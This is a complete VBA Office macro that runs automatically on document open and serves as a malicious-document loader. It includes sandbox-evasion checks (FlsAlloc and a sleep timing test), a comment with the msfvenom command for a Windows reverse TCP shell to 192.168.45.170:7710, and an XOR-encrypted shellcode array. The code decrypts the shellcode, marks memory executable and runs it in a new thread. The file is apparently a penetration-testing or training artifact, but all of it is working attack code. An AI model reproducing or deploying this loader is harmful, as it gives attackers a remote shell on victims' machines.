Private Declare PtrSafe Function CreateThread Lib "kernel32" (ByVal securityAttributes As LongPtr, ByVal stackSize As LongPtr, ByVal startFunction As LongPtr, ByVal threadParameter As LongPtr, ByVal createFlags As LongPtr, ByRef threadId As LongPtr) As LongPtr
Private Declare PtrSafe Function VirtualAlloc Lib "kernel32" (ByVal address As LongPtr, ByVal size As Long, ByVal allocationType As Long, ByVal protection As Long) As LongPtr
Private Declare PtrSafe Function VirtualProtect Lib "kernel32" (ByVal address As LongPtr, ByVal size As Long, ByVal newProtect As Long, ByRef oldProtect As Long) As Long
Private Declare PtrSafe Function RtlMoveMemory Lib "kernel32" (ByVal destination As LongPtr, ByRef source As Any, ByVal length As Long) As Long
Private Declare PtrSafe Function FlsAlloc Lib "kernel32" (ByVal callback As LongPtr) As Long
Private Declare PtrSafe Sub Sleep Lib "kernel32" (ByVal milliseconds As LongPtr)

Function MyMacro()
    Dim Warhead As Variant
    Dim address As LongPtr
    Dim counter As Long
    Dim data As Long
    Dim res As Long
    Dim oldProtect As Long
    Dim tmp As LongPtr
    Dim t1 As Date
    Dim t2 As Date
    Dim time As Long

    ' Exit if FlsAlloc fails (returns FLS_OUT_OF_INDEXES = &HFFFFFFFF on failure)
    If FlsAlloc(tmp) = &HFFFFFFFF Then Exit Function
    
    ' Timing check
    t1 = Now()
    Sleep 2000
    t2 = Now()
    time = DateDiff("s", t1, t2)
    If time < 2 Then Exit Function
    
    ' msfvenom -p windows/shell_reverse_tcp LHOST=192.168.45.170 LPORT=7710 -f csharp
    ' Output from Helpers/XOR_Shellcode_Encrypter_Helper_VBA_3Byte.cs
    Warhead = Array(17, 124, 241, 237, 148, 126, 141, 29, 155, 220, 70, 26, 102, 198, 78, 102, 198, 114, 102, 198, 106, 226, 35, 52, 203, 165, 129, 102, 230, 86, 220, 84, 210, 209, 245, _
2, 239, 184, 94, 44, 91, 115, 236, 83, 55, 152, 123, 44, 186, 31, 44, 253, 31, 60, 209, 149, 174, 102, 212, 6, 104, 84, 10, 161, 149, 174, 102, 220, 102, 189, _
31, 38, 205, 149, 173, 104, 93, 10, 209, 165, 129, 164, 31, 74, 102, 149, 168, 220, 84, 210, 44, 91, 115, 236, 83, 70, 13, 225, 138, 238, 233, 134, 214, 233, 90, _
152, 116, 38, 102, 204, 90, 236, 71, 24, 102, 152, 53, 102, 204, 98, 236, 71, 245, 233, 31, 127, 61, 29, 58, 201, 176, 37, 182, 245, 39, 183, 197, 129, 13, 204, _
33, 183, 31, 108, 4, 20, 129, 18, 107, 35, 133, 250, 27, 153, 148, 22, 154, 253, 16, 132, 192, 22, 161, 227, 88, 234, 107, 171, 220, 79, 45, 190, 199, 45, 190, _
124, 8, 237, 148, 126, 160, 251, 4, 132, 248, 18, 140, 187, 75, 195, 164, 94, 197, 217, 31, 142, 253, 16, 153, 251, 13, 133, 175, 94, 164, 250, 10, 136, 248, 94, _
160, 245, 29, 205, 219, 45, 205, 204, 94, 220, 164, 33, 220, 161, 33, 218, 189, 94, 172, 228, 14, 129, 241, 41, 136, 246, 53, 132, 224, 81, 216, 167, 73, 195, 167, _
72, 205, 188, 53, 165, 192, 51, 161, 184, 94, 129, 253, 21, 136, 180, 57, 136, 247, 21, 130, 189, 94, 174, 252, 12, 130, 249, 27, 194, 165, 77, 220, 186, 78, 195, _
164, 80, 221, 180, 45, 140, 242, 31, 159, 253, 81, 216, 167, 73, 195, 167, 72, 237, 252, 68, 187, 237, 217, 18, 65, 45, 190, 254, 125, 190, 199, 22, 86, 149, 126, _
237, 124, 248, 236, 148, 126, 194, 225, 75, 128, 249, 19, 152, 240, 42, 170, 240, 83, 157, 245, 72, 133, 229, 9, 217, 164, 70, 219, 197, 20, 143, 229, 73, 151, 238, _
9, 156, 173, 11, 129, 195, 38, 156, 224, 24, 166, 230, 61, 170, 228, 77, 190, 228, 6, 220, 198, 46, 174, 214, 57, 172, 248, 38, 161, 254, 46, 170, 254, 60, 181, _
163, 52, 219, 185, 51, 189, 185, 16, 157, 162, 48, 189, 209, 40, 219, 222, 15, 167, 216, 19, 159, 216, 6, 158, 214, 43, 132, 229, 53, 148, 226, 56, 136, 231, 78, _
220, 223, 33, 155, 231, 70, 139, 252, 33, 183, 223, 61, 171, 193, 77, 132, 194, 27, 165, 160, 63, 169, 236, 38, 159, 198, 48, 140, 216, 13, 159, 164, 60, 138, 172, _
41, 152, 254, 38, 131, 204, 7, 149, 247, 40, 134, 203, 79, 153, 210, 75, 192, 204, 6, 129, 223, 29, 151, 213, 8, 169, 219, 46, 137, 250, 41, 213, 197, 17, 143, _
229, 6, 166, 252, 13, 142, 251, 72, 149, 237, 55, 137, 210, 38, 185, 226, 52, 140, 240, 29, 218, 204, 33, 181, 249, 6, 164, 199, 58, 133, 208, 83, 129, 226, 7, _
155, 203, 55, 156, 224, 70, 131, 199, 13, 153, 162, 21, 189, 210, 76, 218, 214, 58, 175, 162, 12, 218, 160, 83, 217, 228, 9, 138, 160, 22, 165, 229, 79, 148, 195, _
77, 148, 228, 83, 133, 251, 19, 237, 196, 22, 186, 29, 225, 43, 107, 171, 100, 82, 45, 133, 148, 76, 5, 16, 45, 190, 199, 41, 190, 194, 22, 6, 193, 80, 214, _
107, 171, 123, 254, 116, 178, 252, 254, 222, 148, 126, 100, 116, 20, 233, 196, 20, 242, 194, 22, 152, 210, 224, 107, 107, 171, 190, 199, 45, 190, 194, 22, 192, 146, 102, _
150, 107, 171, 104, 84, 11, 249, 252, 246, 254, 148, 126, 133, 208, 142, 216, 116, 129, 56, 219, 11, 32, 124, 53, 237, 148, 126, 135, 212, 22, 237, 132, 126, 237, 252, _
126, 237, 212, 126, 190, 252, 38, 73, 199, 155, 18, 65, 237, 190, 199, 247, 10, 195, 22, 237, 180, 126, 237, 199, 40, 133, 134, 232, 100, 118, 129, 56, 17, 190, 153, _
91, 245, 234, 149, 189, 104, 84, 11, 8, 204, 189, 178, 124, 21, 18, 107, 129, 220, 173, 76, 195, 165, 72, 213, 186, 74, 216, 186, 76, 217, 162, 126, 86, 100, 203, _
79, 194, 20, 237, 199, 129, 56)

    ' XOR Decryption Key (3 bytes)
    ' Output from Helpers/XOR_Shellcode_Encrypter_Helper_VBA_3Byte.cs
    Dim key(2) As Byte
    key(0) = 237
    key(1) = 148
    key(2) = 126
    
    ' Decryption Process
    For i = 0 To UBound(Warhead)
        Warhead(i) = Warhead(i) Xor key(i Mod 3)
    Next i

    ' Allocate memory with read/write permissions
    address = VirtualAlloc(0, UBound(Warhead) + 1, &H3000, &H4)  ' MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE
    
    ' Copy shellcode into the allocated memory
    For counter = LBound(Warhead) To UBound(Warhead)
        data = Warhead(counter)
        res = RtlMoveMemory(address + counter, data, 1)
    Next counter
    
    ' Change memory protection to executable
    res = VirtualProtect(address, UBound(Warhead) + 1, &H20, oldProtect) ' PAGE_EXECUTE_READ
    
    ' Create a new thread to execute the shellcode
    res = CreateThread(0, 0, address, 0, 0, 0)
End Function

Sub Document_Open()
    MyMacro
End Sub

Sub AutoOpen()
    MyMacro
End Sub
